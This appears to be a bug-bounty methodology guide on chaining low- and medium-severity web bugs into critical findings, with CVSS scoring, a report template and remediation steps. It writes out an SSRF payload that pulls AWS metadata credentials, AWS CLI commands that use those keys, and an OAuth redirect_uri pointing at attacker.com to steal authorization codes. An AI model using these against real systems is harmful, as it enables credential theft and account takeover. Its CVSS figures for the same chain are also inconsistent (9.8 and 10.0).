# The Low-to-Critical Chain Builder -- Combining Multiple Low/Med Findings

## Summary

You find a low-severity information disclosure (exposes internal hostname), a medium-severity SSRF (only reads local files), and a medium-severity IDOR (leaks non-sensitive order IDs). Each alone is a negligible finding worth $100-$500. But you recognize they form a chain. The info disclosure reveals the cloud metadata endpoint is reachable. The SSRF reads `http://169.254.169.254/latest/meta-data/iam/security-credentials/`. The IDOR lets you enumerate AWS account IDs. You chain the three bugs into full AWS account takeover. The combined chain is Critical severity. You report it as a single finding with a combined CVSS score of 9.8.

## Attacker Mindset

You never dismiss a low-severity bug. You ask: "What capability does this bug give me?" You track capabilities like a toolkit -- "I have an info leak that reveals internal IPs. I have an SSRF that reads files. I have a CSRF that lets me change email. Alone these are nothing. Combined they enable account takeover." Your thinking: "This reflected XSS only triggers in the admin panel and requires interaction. But combined with the CSRF on the user settings endpoint, I make the admin change their own email, then trigger XSS that exfiltrates the password reset token. I turn low-low into critical."

You build a mental capability matrix. Each bug provides one or more primitives: read data within a scope, write data within a scope, trigger an action, bypass a control, access a network segment. You intersect these primitives to find paths to high-value assets.

## Impact Amplification Strategy

You amplify impact by identifying the intersection points between multiple low-severity bugs:

- **The pivot point**: Find the bug that lets you cross trust boundaries. Information leak + SSRF crosses from application layer to cloud layer. CSRF + XSS crosses from normal user to admin. IDOR + privilege escalation crosses from low-privilege user to high-privilege user.

- **The privilege bridge**: One bug elevates your privilege level. Another bug grants access to data at that level. Individually neither is impactful. Together they unlock the entire data store.

- **The bypass chain**: Bug A bypasses an authentication check. Bug B bypasses an authorization check. Bug C exfiltrates data. The bypass chain turns a locked-down application into a completely open one.

- **The timing window**: Bug A is only exploitable during account registration. Bug B is only exploitable during password reset. Bug C is only exploitable during email change. You chain them by triggering all three actions in a single automated sequence within a single session.

## Attack Chain (Concrete Example)

**Stage 1 -- Information Disclosure (Low):** You browse the PDF export feature at `/api/reports/export?id=123`. The PDF includes hidden metadata. You run `exiftool report.pdf` and find the internal field `<field>` contains `<internal-ip>:8080`. The IP is `10.0.1.45` -- an internal service. You have an internal IP.

**Stage 2 -- SSRF (Medium):** You find a webhook testing tool at `/api/webhooks/test`. It accepts a URL parameter and fetches it server-side: `POST /api/webhooks/test` with body `{"url":"http://example.com"}`. You test with `http://10.0.1.45:8080/` and the response includes the internal service's landing page. Your SSRF can reach internal services.

**Stage 3 -- Escalation to Cloud Access (Critical Chain):** You combine the two. The internal IP likely hosts the cloud metadata endpoint proxy. You send `{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}`. The response contains: `["deploy-role"]`. You then fetch `http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role`. The response contains `AccessKeyId`, `SecretAccessKey`, and `Token`. You configure `aws configure` with these credentials. You run `aws sts get-caller-identity` and confirm you are authenticated as the `deploy-role` in the production AWS account.

**Stage 4 -- Full Cloud Account Takeover:** You enumerate the role's permissions. It has `s3:GetObject`, `s3:ListBucket` on `prod-data-*` buckets. You run `aws s3 ls prod-data-users` and find 5 million user records including names, emails, and password hashes. You run `aws ec2 describe-instances` and find the role can also describe EC2 instances. The chain took three bugs rated Low, Medium, Medium and escalated to Critical.

## Chain Matrix

| # | Bug 1 (Severity) | Bug 2 (Severity) | Bug 3 (Severity) | Chained Outcome | Chained CVSS |
|---|---|---|---|---|---|
| 1 | Info leak: internal hostname (Low) | SSRF: fetch any URL (Med) | None | Read cloud metadata endpoint -> IAM keys -> AWS account takeover | 9.8 Critical |
| 2 | Reflected XSS: admin panel (Med) | CSRF: change email (Med) | None | XSS triggers CSRF -> admin email changes -> attacker resets admin password -> full admin access | 8.8 High |
| 3 | IDOR: user ID enumeration (Low) | No rate limit: password reset (Med) | No rate limit: OTP (Med) | Enumerate user IDs -> trigger password reset on each -> brute-force 4-digit OTP -> takeover 10,000 accounts | 9.1 Critical |
| 4 | Path traversal: read files (Med) | Debug endpoint enabled (Low) | Template injection (Med) | Read SSH private keys via path traversal -> access debug shell -> SSTI on admin page -> RCE on server | 9.8 Critical |
| 5 | Open redirect (Low) | OAuth misconfiguration (Med) | Session fixation (Med) | Redirect OAuth callback to attacker server -> intercept auth code -> session fixation locks victim session -> attacker assumes victim session | 8.2 High |

## CVSS Vector & Score

You calculate the chained CVSS based on the combined impact, not the average of individual scores. The chain that starts with info leak + SSRF and ends in cloud account compromise:

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H -- Score: 10.0 (Critical)**

- Attack Vector: Network (all bugs remotely triggerable via HTTP)
- Attack Complexity: Low (no special conditions; the bugs are independently triggerable)
- Privileges Required: None (the info leak and SSRF require no authentication)
- User Interaction: None (all bugs trigger without victim action)
- Scope: Changed (the SSRF crosses from the web application scope to the cloud infrastructure scope)
- Confidentiality: High (you read all cloud data including customer PII)
- Integrity: High (you write to S3 buckets, modify infrastructure)
- Availability: High (you terminate EC2 instances, delete S3 buckets, destroy the infrastructure)

For the XSS + CSRF -> admin takeover chain:

**CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H -- Score: 9.6 (Critical)**

The only difference is User Interaction: Required (admin must click the XSS link). Scope is Changed (attacker assumes admin role).

For the IDOR + OTP brute-force -> mass account takeover chain:

**CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H -- Score: 8.8 (High)**

Privileges Required: Low (attacker needs a valid account to enumerate). Scope: Unchanged (impact stays within the user data domain).

## Chaining Opportunities

- **IDOR to SSRF pivot**: You find an IDOR that leaks internal IP addresses from the `X-Internal-Host` response header. You combine this with a Server-Side Request Forgery in the document preview feature. The SSRF was previously considered Low severity because you did not know which internal endpoints to target. Now you have a list of internal services, including the Jenkins server, the Kubernetes API server, and the cloud metadata proxy.

- **CSRF to XSS pivot**: You find a CSRF in the email change endpoint and a self-XSS in the profile name field. Alone, the CSRF cannot steal anything because you cannot read the response. The self-XSS only affects your own account. Combined: the CSRF changes the admin's email to your email. The password reset goes to you. You reset the admin password. You log in as admin. The admin's XSS payload now runs in your session and exfiltrates internal data.

- **Open redirect to OAuth token theft**: You find an open redirect in the SSO login flow and discover the OAuth redirect URI does not validate the `redirect_uri` parameter against a whitelist. You construct a URL: `https://sso.target.com/oauth/authorize?client_id=app&redirect_uri=https://attacker.com/&response_type=code`. The open redirect forwards the victim to `https://attacker.com/?code=...`. You extract the authorization code, exchange it for an access token, and log in as the victim.

- **Path traversal to RCE chain**: You find a path traversal in the file download endpoint that reads arbitrary files. You combine it with a debug endpoint that executes Python code. You read the SSH host key via path traversal, use it to authenticate to the server, then trigger the debug endpoint to execute arbitrary Python commands as root.

## Report Template

```
**Vulnerability Chain:** [Low] Info Disclosure + [Med] SSRF -> [Critical] AWS Account Takeover

**Target:** <target-application>

**Bug 1: Information Disclosure (Low)**
- Endpoint: GET /api/reports/export?id=123
- Impact: Internal IP 10.0.1.45:8080 exposed in PDF metadata
- Proof: [Link to PDF showing internal IP]

**Bug 2: Server-Side Request Forgery (Medium)**
- Endpoint: POST /api/webhooks/test
- Payload: {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
- Impact: SSRF reaches cloud metadata endpoint

**Chained Exploit: Full AWS Account Takeover (Critical)**
1. Fetch metadata: POST /api/webhooks/test with url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
2. Extract IAM role: deploy-role
3. Fetch credentials: url=http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role
4. Response includes: {"AccessKeyId": "AKIA...", "SecretAccessKey": "...", "Token": "..."}
5. Configure AWS CLI with these credentials
6. Run: aws s3 ls prod-data-users -- reveals 5M user records

**Impact:**
- Full read/write access to production AWS account
- Exfiltration of 5M user records (PII including email, password hashes)
- Ability to terminate infrastructure, modify data, deploy malicious resources

**Chained CVSS:** AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H (10.0 Critical)

**Remediation:**
- Remove internal IPs from PDF metadata export
- Implement SSRF protection: block 169.254.0.0/16, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16
- Apply network-level egress filtering to prevent metadata endpoint access
- Use IMDSv2 (session-based) for EC2 metadata to require token
- Restrict IAM role permissions following least-privilege principle
```

## Business Risk

Chained vulnerabilities represent the highest-risk class of finding because they exploit systemic weaknesses rather than individual bugs. The business risk scales exponentially with each additional link in the chain:

- **Systemic failure**: A chain shows that the organization has multiple independent security controls that all fail simultaneously. This indicates a broken security architecture. Fixing individual bugs does not fix the systemic issue. The organization remains vulnerable to new chains using different bugs.

- **Crown jewel exposure**: Chains almost always target the highest-value assets: cloud infrastructure, admin accounts, customer databases, production servers. A single chain can expose 100% of the organization's sensitive data.

- **Remediation cost**: Fixing a chain requires cross-team coordination. The info leak belongs to the backend team. The SSRF belongs to the platform team. The IAM misconfiguration belongs to the cloud security team. No single team owns the fix. This delays remediation and increases exposure window.

- **Attacker ROI**: Chains give attackers maximum return per exploit. One chain often yields the same access as ten critical severity standalone bugs. Attackers actively search for chain opportunities. Bug bounty programs that pay for individual severity miss the real risk.

- **Financial exposure**: A chain leading to AWS account takeover exposes the organization to cloud resource abuse (cryptomining costs of $50K-$500K per day), data breach notification costs ($200-$300 per affected record), ransomware (average $812K payout in 2024), and business interruption (average $1.5M per day of downtime).
